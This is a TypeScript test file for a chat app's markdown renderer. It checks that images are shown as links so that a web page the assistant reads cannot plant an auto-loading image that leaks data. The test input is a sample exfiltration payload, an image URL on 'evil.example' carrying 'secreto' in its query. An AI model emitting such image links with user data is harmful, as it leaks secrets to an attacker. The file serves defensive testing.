// @vitest-environment jsdom
//
// Model output may carry text planted by a web page the assistant read. An
// <img> would load by itself and could carry data out in its URL, so the
// markdown renderer shows images as links instead.
import { afterEach, describe, expect, it } from 'vitest'
import { act } from 'react'
import { createRoot, type Root } from 'react-dom/client'
import { I18nProvider } from '@/i18n'
import { Markdown } from './markdown'

let root: Root | null = null
let host: HTMLDivElement | null = null

afterEach(() => {
  act(() => root?.unmount())
  host?.remove()
  root = null
  host = null
})

function render(text: string): HTMLDivElement {
  host = document.createElement('div')
  document.body.appendChild(host)
  root = createRoot(host)
  act(() => root!.render(<I18nProvider initialLocale="es"><Markdown>{text}</Markdown></I18nProvider>))
  return host
}

describe('Markdown images', () => {
  it('renders an image as a link and never as an <img>', () => {
    const el = render('Mira ![foto](https://evil.example/p.png?d=secreto)')
    expect(el.querySelector('img')).toBeNull()
    const link = el.querySelector('a')!
    expect(link.getAttribute('href')).toBe('https://evil.example/p.png?d=secreto')
    expect(link.textContent).toContain('foto')
  })
})
